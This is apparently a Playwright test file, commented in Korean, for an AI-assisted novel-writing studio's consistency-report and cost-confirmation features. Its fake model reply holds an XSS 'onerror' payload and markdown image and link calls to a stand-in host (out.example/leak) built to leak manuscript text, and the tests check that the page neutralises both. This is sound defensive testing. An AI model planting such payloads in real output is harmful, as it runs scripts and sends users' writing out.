import { test, expect, type Browser, type Page } from '@playwright/test';
import fs from 'node:fs';
import http from 'node:http';
import path from 'node:path';
import type { AddressInfo } from 'node:net';
import { ADMIN_STATE } from '../fixtures';
import { login, uniq } from '../helpers';

// 일관성 점검과 실행 전 확인 (D-327). 모델은 이 파일이 띄우는 가짜 서버가 흉내 낸다 — 예상·저장·한도는 진짜 서버의 것이다.
// STUDIO_SHOTS=폴더 를 주면 화면을 밝은·어두운, 1440·390 폭으로 그 폴더에 남긴다.

const REPORT = [
  '## 폐역 시점이 두 가지로 적힘',
  '- **1화 막차**에서는 “육 년 전에 폐역”, **3화 장부**에서는 “팔 년 전 마지막 열차”입니다.',
  '- 뒤 회차는 모두 육 년을 따릅니다.',
  '## 수칙이 지켜지지 않음',
  '- **2화 꼬리표**에서 서이도가 날짜를 말합니다. <img src=x onerror="window.__xss=1">',
  // 저장된 리포트를 여는 것만으로 바깥을 부르면 안 된다.
  '![증거](https://out.example/leak?q=원고) <img src="https://out.example/b.png"> [자료](https://out.example/doc)',
].join('\n\n');
const STORY = '청운역은 육 년 전에 폐역이 됐다. 그날 밤 서이도는 승강장 끝에서 불빛 하나를 보았다. 아무도 내리지 않는 역에 열차가 섰다.';

test.describe('일관성 점검', () => {
  test.use({ storageState: ADMIN_STATE });
  test.describe.configure({ mode: 'serial' });

  let llm: http.Server;
  let status = 200;
  let reply = REPORT;
  let asked: string[] = [];
  /** 답을 붙잡아 두는 문 — 열기 전까지 모델이 답하지 않는다. */
  let gate: Promise<void> = Promise.resolve();
  let preset = '';
  let base = '';
  const presetForm = (over: Record<string, string> = {}) => ({
    name: `e2e-점검-${uniq()}`, provider: 'openai_compat', model: 'fake-model', base_url: base, context_window: '32000',
    limit_output: 'on', output_tokens: '4000', price_in: '3', price_out: '15', price_currency: 'USD', ...over,
  });

  /** 화면과 같은 세션으로 폼을 보낸다. */
  async function post(page: Page, url: string, form: Record<string, string>) {
    const html = await (await page.request.get('/studio/new')).text();
    const csrf_token = html.match(/name="csrf_token" value="([^"]+)"/)![1];
    return page.request.post(url, { form: { csrf_token, ...form }, headers: { accept: 'application/json', 'x-requested-with': 'fetch' } });
  }
  /** 회차 다섯(앞의 `written` 개는 쓴 것)이 있는 책. */
  async function book(page: Page, written = 3) {
    const res = await post(page, '/studio', { title: `E2E점검 ${uniq()}`, kind: 'fiction', model_preset: 'local' });
    const pid = res.url().match(/\/studio\/(\d+)/)![1];
    await post(page, `/studio/${pid}/outline/add`, { kind: 'chapter', title: '첫 장' });
    const parent_id = (await (await page.request.get(`/studio/${pid}/outline`)).text()).match(/name="parent_id" value="(\d+)"/)![1];
    for (const title of ['막차', '꼬리표', '장부', '레일', '첫차']) await post(page, `/studio/${pid}/outline/add`, { kind: 'section', parent_id, title });
    const rows: { id: number }[] = await (await page.request.get(`/studio/${pid}/outline/status`)).json();
    const ids = rows.map((r) => String(r.id));
    for (const id of ids.slice(0, written))
      expect((await post(page, `/studio/${pid}/node/${id}/edit`, { content: STORY, base_version: '0' })).status()).toBe(200);
    await post(page, `/studio/${pid}/bible/character/add`, { name: '서이도' });
    return { pid, ids };
  }
  const dlg = (page: Page) => page.locator('#est-dlg');
  const noSideScroll = (page: Page) => page.evaluate(() => document.documentElement.scrollWidth <= innerWidth);

  /** 테마를 바꿔 건다 — 어두운 테마는 사이트의 dark 테마 파일 그대로다. 색이 바뀌는 전환이 끝날 때까지 기다린다. */
  async function theme(page: Page, dark: boolean) {
    await page.locator('link[rel=stylesheet][href*="/themes/"]').evaluate((el: HTMLLinkElement, dark) => new Promise<void>((done) => {
      const to = dark ? '/themes/dark/assets/style.css' : (el.dataset.light ??= el.getAttribute('href')!);
      el.dataset.light ??= el.getAttribute('href')!;
      if (el.getAttribute('href') === to) return done();
      el.onload = () => done();
      el.setAttribute('href', to);
    }), dark);
    await page.waitForTimeout(400);
  }
  /** 밝은·어두운 × 1440·390 캡처. */
  async function shot(page: Page, name: string) {
    const dir = process.env.STUDIO_SHOTS;
    if (!dir) return;
    fs.mkdirSync(dir, { recursive: true });
    const size = page.viewportSize()!;
    for (const [w, h] of [[1440, 900], [390, 844]]) {
      await page.setViewportSize({ width: w, height: h });
      for (const dark of [false, true]) {
        await theme(page, dark);
        await page.screenshot({ path: path.join(dir, `${name}-${w}-${dark ? '어두운' : '밝은'}.png`) });
      }
    }
    await theme(page, false);
    await page.setViewportSize(size);
  }
  /** 글자와 그 바탕의 대비(WCAG 2.x 상대 휘도). 바탕이 비치면 불투명한 조상까지 올라가 겹쳐 센다. */
  async function contrast(page: Page, selector: string) {
    return page.locator(selector).first().evaluate((el) => {
      const rgba = (c: string) => { const m = c.match(/[\d.]+/g)!.map(Number); return [m[0], m[1], m[2], m[3] ?? 1]; };
      const over = (top: number[], under: number[]) => [0, 1, 2].map((i) => top[i] * top[3] + under[i] * (1 - top[3])).concat(1);
      const layers: number[][] = [];
      for (let n: Element | null = el; n; n = n.parentElement) {
        const bg = rgba(getComputedStyle(n).backgroundColor);
        if (bg[3] > 0) layers.push(bg);
        if (bg[3] === 1) break;
      }
      const back = layers.reduceRight((under, top) => over(top, under), [255, 255, 255, 1]);
      const text = over(rgba(getComputedStyle(el).color), back);
      const lum = (c: number[]) => { const [r, g, b] = c.map((v) => { const x = v / 255; return x <= 0.04045 ? x / 12.92 : ((x + 0.055) / 1.055) ** 2.4; }); return 0.2126 * r + 0.7152 * g + 0.0722 * b; };
      const [hi, lo] = [lum(text), lum(back)].sort((a, b) => b - a);
      return (hi + 0.05) / (lo + 0.05);
    });
  }

  test.beforeAll(async ({ browser, baseURL }) => {
    llm = http.createServer((req, res) => {
      let body = '';
      req.on('data', (c) => { body += c; });
      req.on('end', async () => {
        asked.push(body);
        await gate;
        res.statusCode = status;
        res.setHeader('content-type', 'application/json');
        res.end(JSON.stringify({ choices: [{ message: { content: reply } }] }));
      });
    });
    await new Promise<void>((done) => llm.listen(0, '127.0.0.1', done));
    base = `http://127.0.0.1:${(llm.address() as AddressInfo).port}/v1`;
    const ctx = await browser.newContext({ baseURL, storageState: ADMIN_STATE });
    const page = await ctx.newPage();
    const form = presetForm();
    await post(page, '/admin/ai/preset', form);
    preset = (await (await page.request.get('/admin/ai')).text()).split(`<b>${form.name}</b>`)[1].match(/action="\/admin\/ai\/preset\/(\d+)"/)![1];
    for (const purpose of ['studio_planner', 'studio_writer', 'studio_critic']) await post(page, '/admin/ai/assign', { purpose, preset_id: preset });
    await ctx.close();
  });
  test.afterAll(async ({ browser, baseURL }) => {
    const ctx = await browser.newContext({ baseURL, storageState: ADMIN_STATE });
    const page = await ctx.newPage();
    for (const purpose of ['studio_planner', 'studio_writer', 'studio_critic']) await post(page, '/admin/ai/assign', { purpose, preset_id: '0' });
    if (preset) await post(page, `/admin/ai/preset/${preset}/delete`, {});
    await ctx.close();
    llm.closeAllConnections();
    await new Promise((done) => llm.close(done));
  });
  test.beforeEach(async ({ context }) => {
    status = 200;
    reply = REPORT;
    asked = [];
    gate = Promise.resolve();
    await context.route((u) => !['127.0.0.1', 'localhost'].includes(u.hostname), (r) => r.abort());
  });

  test('누르기 전 예상 → 읽는 중 → 결과 → 이력', async ({ page }) => {
    const b = await book(page);
    const outside: string[] = [];
    page.on('request', (r) => { if (r.url().includes('out.example')) outside.push(r.url()); });
    await page.goto(`/studio/${b.pid}/report`);
    await expect(page.getByRole('heading', { level: 1 })).toHaveText('일관성 점검');
    const est = page.locator('#rp-est');
    await expect(est).toContainText(/\$0\.\d+ ~ \$0\.\d+/);
    await expect(est).toContainText('추정값입니다. 실제 청구액과 다를 수 있습니다.');
    await expect(est).toContainText('쓰기 최대 4,000');
    await expect(est).toContainText('회차 요약 3개');
    await expect(page.getByText('아직 저장된 리포트가 없습니다.')).toBeVisible();
    expect(asked, '예상은 모델을 부르지 않는다').toHaveLength(0);
    await shot(page, '빈이력-예상');

    // 답을 기다리는 화면 — 204 는 화면을 옮기지 않으므로 그 상태로 머문다.
    await page.route('**/report/run', (r) => r.fulfill({ status: 204 }));
    await page.getByRole('button', { name: '점검 시작' }).focus();
    await page.keyboard.press('Enter');
    await expect(page.getByRole('status').filter({ hasText: '작품을 읽는 중입니다' })).toBeVisible();
    await expect(page.locator('#rp-est')).toBeFocused();
    await expect(page.getByRole('button', { name: '점검 시작' })).toHaveCount(0);
    await shot(page, '실행중');
    await page.unroute('**/report/run');
    await page.reload();
    await page.getByRole('button', { name: '점검 시작' }).click();
    await page.waitForURL(/\/report\/\d+$/);
    await expect(page.getByRole('heading', { level: 1 })).toHaveText('폐역 시점이 두 가지로 적힘');
    await expect(page.locator('.rp-text')).toContainText('뒤 회차는 모두 육 년을 따릅니다.');
    await expect(page.locator('.rp-open a')).toHaveText(['1화 막차 열기', '2화 꼬리표 열기', '3화 장부 열기']);
    await expect(page.locator('.rp-open a').first()).toHaveAttribute('href', `/studio/${b.pid}/node/${b.ids[0]}`);
    expect(await page.evaluate(() => (window as unknown as { __xss?: number }).__xss)).toBeUndefined();
    await expect(page.locator('.rp-text img')).toHaveCount(0);
    await expect(page.locator('.rp-text a')).toHaveAttribute('rel', 'noopener noreferrer nofollow');
    expect(outside, '리포트를 여는 것만으로 바깥을 부르지 않는다').toEqual([]);
    await shot(page, '결과');
    // 새로고침은 다시 돌리지 않는다.
    await page.reload();
    expect(asked).toHaveLength(1);

    await page.getByRole('link', { name: '점검 화면으로' }).click();
    await expect(page.locator('.rp-hist li')).toHaveCount(1);
    await expect(page.locator('.rp-hist li')).toContainText('폐역 시점이 두 가지로 적힘');
    await expect(page.locator('.rp-hist li')).toContainText(/읽기 [\d,]+ ~ [\d,]+토큰\(추정\) · \$0\./);
    await shot(page, '이력');
    await page.getByRole('link', { name: /리포트 보기$/ }).click();
    await expect(page).toHaveURL(/\/report\/\d+$/);
  });

  test('숨긴 설정이 있으면 알리고, 도는 중이면 막고, 지울 수 있다', async ({ page }) => {
    const b = await book(page);
    const url = `/studio/${b.pid}/report`;
    expect((await post(page, `${url}/run`, {})).url()).toMatch(/\/report\/\d+$/);
    const people = await (await page.request.get(`/studio/${b.pid}/bible`)).text();
    const who = people.match(/bible\/character\/(\d+)\//)![1];
    const hide = (hidden: string) => post(page, `/studio/${b.pid}/bible/character/${who}/visibility`, { hidden, field: '' });
    expect((await hide('1')).status()).toBe(200);
    await page.goto(url);
    await expect(page.locator('.rp-hist li')).toContainText('이 점검 뒤에 숨긴 설정이 있습니다');
    await shot(page, '이력-숨김표시');
    await page.getByRole('link', { name: /리포트 보기$/ }).click();
    await expect(page.locator('.rp-note')).toContainText('이 점검 뒤에 숨긴 설정이 있습니다');
    await shot(page, '결과-숨김표시');
    for (const dark of [false, true]) {
      await theme(page, dark);
      for (const s of ['.rp-note', '.rp-del .btn']) expect(await contrast(page, s), `${s} ${dark}`).toBeGreaterThanOrEqual(4.5);
    }
    await theme(page, false);

    // 답을 기다리는 동안 다른 탭 — 도는 중이라고 말하고 단추를 막는다. 그 사이에 숨기면 결과를 버린다.
    let release = () => {};
    gate = new Promise((done) => { release = done; });
    const running = post(page, `${url}/run`, {});
    await expect.poll(() => asked.length).toBe(2);
    expect((await post(page, `${url}/run`, {})).url()).toContain('err=busy');
    await page.goto(url);
    await expect(page.getByText('점검이 이미 돌고 있습니다.')).toBeVisible();
    await expect(page.getByRole('button', { name: '점검 시작' })).toBeDisabled();
    await shot(page, '도는중');
    expect((await hide('0')).status()).toBe(200);
    expect((await hide('1')).status()).toBe(200);
    release();
    expect((await running).url()).toContain('err=hidden');
    expect(asked).toHaveLength(2);
    await page.goto(`${url}?err=hidden`);
    await expect(page.getByRole('alert')).toContainText('점검하는 사이에 설정을 숨겨 결과를 버렸습니다.');
    await shot(page, '숨겨서버림');

    await expect(page.locator('.rp-hist li')).toHaveCount(1);
    await page.getByRole('link', { name: /리포트 보기$/ }).click();
    const del = page.getByRole('button', { name: '이 리포트 지우기' });
    page.once('dialog', (d) => d.dismiss());
    await del.click();
    await expect(del).toBeVisible();
    page.once('dialog', (d) => d.accept());
    await del.focus();
    await page.keyboard.press('Enter');
    await page.waitForURL((u) => u.pathname === url);
    await expect(page.getByText('아직 저장된 리포트가 없습니다.')).toBeVisible();
  });

  test('확인 창 — 비평 적용과 재개도 여러 절을 합쳐 묻는다', async ({ page }) => {
    const b = await book(page);
    reply = JSON.stringify({ overall: '문장이 고르지 않습니다.', sections: [{ no: 1, issue: '전개가 급합니다', suggestion: '머뭇거림을 더하세요' }, { no: 3, issue: '대사가 깁니다' }] });
    await page.goto(`/studio/${b.pid}/outline`);
    await page.locator('form[action$="/critique"]').first().getByRole('button').click();
    await dlg(page).getByRole('button', { name: '비평 시작' }).click();
    const flagged = page.getByRole('button', { name: '지적된 절만 퇴고 (2)' }), whole = page.getByRole('button', { name: '장 전체 퇴고' });
    await expect(flagged).toBeVisible();
    page.on('dialog', () => { throw new Error('두 번 묻지 않는다'); });
    const sent: string[] = [];
    page.on('request', (r) => { if (r.method() === 'POST') sent.push(r.postData() ?? ''); });
    for (const [button, n] of [[whole, 3], [flagged, 2]] as const) {
      await button.focus();
      await page.keyboard.press('Enter');
      await expect(dlg(page).getByRole('heading')).toHaveText(`${n}개 절 퇴고를 시작할까요?`);
      await expect(dlg(page)).toContainText(`보통 ${n}회, 최대 ${n * 2}회`);
      await expect(dlg(page)).toContainText(/\$0\.\d+ ~ \$\d+\.\d+/);
      if (n === 2) break;
      await page.keyboard.press('Escape');
      await expect(button).toBeFocused();
    }
    await shot(page, '확인창-비평퇴고');
    expect(sent).toEqual([]);
    let release = () => {};
    gate = new Promise((done) => { release = done; });
    await dlg(page).getByRole('button', { name: '퇴고 시작' }).click();
    await page.waitForURL(/started=2/);
    expect(sent).toHaveLength(1);
    expect(sent[0]).toContain('scope=flagged');

    await post(page, `/studio/${b.pid}/write/stop`, {});
    release();
    // 멈춘 책의 "재개" — 대기 중인 것을 합쳐 묻는다. 워커가 먼저 집지 못하게 멈춘 채로 쌓는다.
    await post(page, `/studio/${b.pid}/write/start`, {});
    await post(page, `/studio/${b.pid}/write/pause`, {});
    await page.goto(`/studio/${b.pid}`);
    const resume = page.locator('form[action$="/write/resume"]').getByRole('button');
    await resume.click();
    await expect(dlg(page).getByRole('heading')).toHaveText(/^대기 중인 [12]개 작업을 재개할까요\?$/);
    await shot(page, '확인창-재개');
    await dlg(page).getByRole('button', { name: '재개' }).click();
    await expect(page.locator('form[action$="/write/pause"]')).toBeVisible();
    await post(page, `/studio/${b.pid}/write/stop`, {});
  });

  test('모델이 답하지 않으면 까닭을 말하고 이력에 남기지 않는다', async ({ page }) => {
    const b = await book(page);
    status = 500;
    await page.goto(`/studio/${b.pid}/report`);
    await page.getByRole('button', { name: '점검 시작' }).click();
    await expect(page.getByRole('alert')).toContainText('점검을 끝내지 못했습니다.');
    await expect(page.getByRole('alert')).toContainText('리포트는 저장하지 않았습니다.');
    await expect(page.locator('.rp-hist li')).toHaveCount(0);
    await expect(page.getByRole('button', { name: '점검 시작' })).toBeEnabled();
    await shot(page, '실패');
  });

  test('단가 — 관리자 화면에서 적고, 비우면 금액을 내지 않고, 0 이면 0원이다', async ({ page }) => {
    const b = await book(page);
    const cost = page.locator('#rp-est .rp-cost');
    for (const [price, want, sub] of [['', '금액을 알 수 없습니다', '이 모델에 단가가 등록되지 않았습니다.'], ['0', '0원', '단가가 0으로 등록된 모델입니다.']]) {
      await post(page, `/admin/ai/preset/${preset}`, presetForm({ price_in: price, price_out: price }));
      await page.goto(`/studio/${b.pid}/report`);
      await expect(cost).toHaveText(want);
      await expect(page.locator('#rp-est')).toContainText(sub);
      await shot(page, price ? '공짜' : '단가모름');
    }
    await page.goto('/admin/ai');
    const form = page.locator(`form[action="/admin/ai/preset/${preset}"]`);
    await form.evaluate((f) => { for (let n: Element | null = f; n; n = n.parentElement) if (n instanceof HTMLDetailsElement) n.open = true; });
    await expect(form.locator('[name=price_in]')).toHaveValue('0');
    await post(page, `/admin/ai/preset/${preset}`, presetForm({ price_in: '0.075', price_out: '15' }));
    await page.reload();
    await expect(form.locator('[name=price_in]')).toHaveValue('0.075');
    await expect(form.locator('[name=price_currency]')).toHaveValue('USD');
    await post(page, `/admin/ai/preset/${preset}`, presetForm());
  });

  test('오늘 한도를 다 썼으면 누르기 전에 알리고 단추를 막는다', async ({ page, browser, baseURL }) => {
    test.setTimeout(120_000);
    // 관리자의 한도를 쓰면 다른 시험이 막힌다 — 이 시험만의 회원을 만든다.
    const name = uniq('quota');
    const group = `E2E작가 ${uniq()}`;
    await post(page, '/admin/roles', { name: group, rank: '2', caps: 'studio' });
    await post(page, '/admin/members', { username: name, password: 'e2epass123!', nickname: name });
    const roles = await (await page.request.get('/admin/roles')).text();
    const gid = roles.match(new RegExp(`action="/admin/roles/(\\d+)/edit"(?:(?!</form>)[\\s\\S])*?value="${group}"`))![1];
    const uid = (await (await page.request.get(`/admin/members?q=${name}`)).text()).match(/\/admin\/members\/(\d+)/)![1];
    await post(page, `/admin/members/${uid}/groups`, { groups: gid });
    const ctx = await (browser as Browser).newContext({ baseURL, storageState: undefined });
    const mine = await ctx.newPage();
    await login(mine, name, 'e2epass123!');
    const b = await book(mine);
    for (let i = 0; i < 80; i++) {
      const res = await post(mine, `/studio/${b.pid}/report/run`, {});
      if (res.url().endsWith('err=quota')) break;
      expect(res.url()).toMatch(/\/report\/\d+$/);
    }
    await mine.goto(`/studio/${b.pid}/report`);
    await expect(mine.getByRole('alert')).toContainText('오늘 쓸 수 있는 AI 사용량을 다 썼습니다.');
    await expect(mine.getByRole('button', { name: '점검 시작' })).toBeDisabled();
    await expect(mine.locator('.rp-hist li').first()).toBeVisible();
    await shot(mine, '한도');
    // 확인 창도 알린다. 막지는 않는다 — 자정이 지났을 수 있다.
    await mine.goto(`/studio/${b.pid}/node/${b.ids[3]}`);
    await mine.locator('#sw-t-ai').click();
    await mine.locator('#sw-p-ai form[action$="/regenerate"] button').click();
    await expect(dlg(mine).getByRole('alert')).toContainText('오늘 쓸 수 있는 AI 사용량을 다 썼습니다.');
    await shot(mine, '확인창-한도');
    await ctx.close();
    await post(page, `/admin/members/${uid}/delete`, {});
    await post(page, `/admin/roles/${gid}/delete`, {});
  });

  test('확인 창 — 그만두면 아무 일도 없고, 시작하면 원래대로 간다', async ({ page }) => {
    const b = await book(page);
    const sent: string[] = [];
    page.on('request', (r) => { if (r.method() === 'POST') sent.push(new URL(r.url()).pathname); });
    page.on('dialog', () => { throw new Error('두 번 묻지 않는다'); });
    await page.goto(`/studio/${b.pid}/outline`);
    const all = page.locator('form[action$="/write/start"]').last().getByRole('button');
    await all.focus();
    await page.keyboard.press('Enter');
    await expect(dlg(page).getByRole('heading')).toHaveText('2개 절 집필을 시작할까요?');
    await expect(dlg(page)).toContainText(/\$0\.\d+ ~ \$\d+\.\d+/);
    await expect(dlg(page)).toContainText('보통 4회, 최대 8회');
    await shot(page, '확인창-집필');
    // 초점은 창 안에 머물고, Esc 로 닫으면 누른 단추로 돌아온다.
    for (let i = 0; i < 5; i++) {
      await page.keyboard.press('Tab');
      expect(await page.evaluate(() => document.activeElement === document.body || !!document.activeElement!.closest('#est-dlg'))).toBe(true);
    }
    await page.keyboard.press('Escape');
    await expect(dlg(page)).toBeHidden();
    await expect(all).toBeFocused();
    await all.click();
    await dlg(page).getByRole('button', { name: '그만두기' }).click();
    await expect(dlg(page)).toBeHidden();
    expect(sent).toEqual([]);
    expect(asked, '묻는 동안 모델을 부르지 않는다').toHaveLength(0);

    // 비평은 장을 고른 폼이다.
    await page.locator('form[action$="/critique"]').first().getByRole('button').click();
    await expect(dlg(page).getByRole('heading')).toHaveText('‘첫 장’ 비평을 시작할까요?');
    await dlg(page).getByRole('button', { name: '그만두기' }).click();

    await page.locator('form[action$="/write/start"]').last().getByRole('button').click();
    await dlg(page).getByRole('button', { name: '집필 시작' }).click();
    await expect.poll(() => sent).toEqual([`/studio/${b.pid}/write/start`]);

    // 할 일이 없으면 묻지 않는다 — 원래 안내가 말한다.
    const done = await book(page, 5);
    sent.length = 0;
    await page.goto(`/studio/${done.pid}/outline`);
    await page.locator('form[action$="/write/start"]').first().getByRole('button').click();
    await expect.poll(() => sent).toEqual([`/studio/${done.pid}/write/start`]);
  });

  test('확인 창 — 집필 화면과 목차에서 한 번만 묻고, 지시문도 센다', async ({ page }) => {
    const b = await book(page);
    const sent: string[] = [];
    page.on('request', (r) => { if (r.method() === 'POST') sent.push(`${new URL(r.url()).pathname}?${r.postData() ?? ''}`); });
    page.on('dialog', () => { throw new Error('두 번 묻지 않는다'); });
    let release = () => {};
    gate = new Promise((done) => { release = done; });
    await page.goto(`/studio/${b.pid}/node/${b.ids[0]}`);
    await page.locator('#sw-t-ai').click();
    const review = page.locator('#sw-p-ai').getByRole('button', { name: 'AI 퇴고' });
    const tokens = async () => {
      await review.click();
      await expect(dlg(page).getByRole('heading')).toHaveText('‘막차’ 퇴고를 시작할까요?');
      const high = (await dlg(page).innerText()).match(/읽기 [\d,]+ ~ ([\d,]+)/)![1];
      await page.keyboard.press('Escape');
      return Number(high.replaceAll(',', ''));
    };
    const plain = await tokens();
    await page.locator('#sw-rev-dir').fill('문장을 짧게 끊어 주세요. '.repeat(20));
    expect(await tokens()).toBeGreaterThan(plain + 300);
    await review.click();
    await expect(dlg(page)).toContainText('이 절을 AI로 퇴고합니다');
    await dlg(page).getByRole('button', { name: '퇴고 시작' }).click();
    await expect.poll(() => sent.filter((s) => s.includes('/review')).length).toBe(1);
    expect(decodeURIComponent(sent.find((s) => s.includes('/review'))!)).toContain('directive=');

    await page.goto(`/studio/${b.pid}/outline`);
    // 글이 있는 절은 목차에서 집필 화면으로 가서 다시 쓴다.
    await page.locator('.ol-row').nth(2).getByRole('link', { name: '집필 화면 열기' }).click();
    await expect(page.locator('#sw-p-ai'), '마지막에 연 AI 탭이 열려 있다').toBeVisible();
    const write = page.locator('#sw-p-ai form[action$="/regenerate"] button');
    await write.click();
    await expect(dlg(page).getByRole('heading')).toHaveText('‘장부’ 집필을 시작할까요?');
    await page.keyboard.press('Escape');
    await expect(dlg(page)).toBeHidden();
    await expect(write, '초점은 누른 단추로 돌아온다').toBeFocused();
    expect(sent.filter((s) => s.includes('/regenerate'))).toHaveLength(0);
    await write.click();
    await dlg(page).getByRole('button', { name: '집필 시작' }).click();
    await expect.poll(() => sent.filter((s) => s.includes('/regenerate')).length).toBe(1);
    release();
  });

  test('확인 창 — 예상을 받지 못해도 비용을 모르는 채로 시작할 수 있다', async ({ page }) => {
    const b = await book(page);
    await page.route('**/estimate?**', (r) => r.abort());
    await page.goto(`/studio/${b.pid}/outline`);
    let started = 0;
    await page.route('**/write/start', (r) => { started++; return r.fulfill({ status: 204 }); });
    await page.locator('form[action$="/write/start"]').last().getByRole('button').click();
    await expect(dlg(page)).toContainText('예상 비용을 계산하지 못했습니다.');
    await dlg(page).getByRole('button', { name: '집필 시작' }).click();
    await expect.poll(() => started).toBe(1);
  });

  test('320·390·1440 폭에서 가로로 넘치지 않고, 글자 대비가 4.5 를 넘는다', async ({ page }) => {
    const b = await book(page);
    status = 500;
    await page.goto(`/studio/${b.pid}/report`);
    await page.getByRole('button', { name: '점검 시작' }).click();
    await expect(page.getByRole('alert')).toBeVisible();
    status = 200;
    const seen = ['.rp-note.bad', '.rp-dl dt', '.rp-dl dd', '.rp-cost', '.rp-sub', '.rp-head p', '.rp-head h1', '#rp-go'];
    for (const dark of [false, true]) {
      await theme(page, dark);
      for (const s of seen) expect(await contrast(page, s), `${s} ${dark ? '어두운' : '밝은'}`).toBeGreaterThanOrEqual(4.5);
    }
    await theme(page, false);
    const { pid } = b;
    const run = await post(page, `/studio/${pid}/report/run`, {});
    for (const url of [`/studio/${pid}/report`, run.url()])
      for (const width of [320, 390, 1440]) {
        await page.setViewportSize({ width, height: 800 });
        await page.goto(url);
        expect(await noSideScroll(page), `${url} ${width}`).toBe(true);
        if (width < 821)
          for (const box of await page.locator('.rp-wrap .btn:visible').evaluateAll((els) => els.map((e) => e.getBoundingClientRect().height)))
            expect(box).toBeGreaterThanOrEqual(44);
      }
    for (const dark of [false, true]) {
      await theme(page, dark);
      for (const s of ['.rp-text', '.rp-meta', '.rp-back', '.rp-raw', '.rp-text a']) expect(await contrast(page, s), `${s} ${dark}`).toBeGreaterThanOrEqual(4.5);
    }
    await page.setViewportSize({ width: 320, height: 640 });
    await page.goto(`/studio/${pid}/outline`);
    await page.locator('form[action$="/write/start"]').last().getByRole('button').click();
    await expect(dlg(page).getByRole('button', { name: '집필 시작' })).toBeEnabled();
    expect(await dlg(page).evaluate((d) => d.scrollWidth <= d.clientWidth && d.getBoundingClientRect().right <= innerWidth)).toBe(true);
    for (const dark of [false, true]) {
      await theme(page, dark);
      for (const s of ['#est-title', '#est-dlg .rp-dl dt', '#est-dlg .rp-sub', '#est-yes', '#est-no']) expect(await contrast(page, s), `${s} ${dark}`).toBeGreaterThanOrEqual(4.5);
    }
  });
});
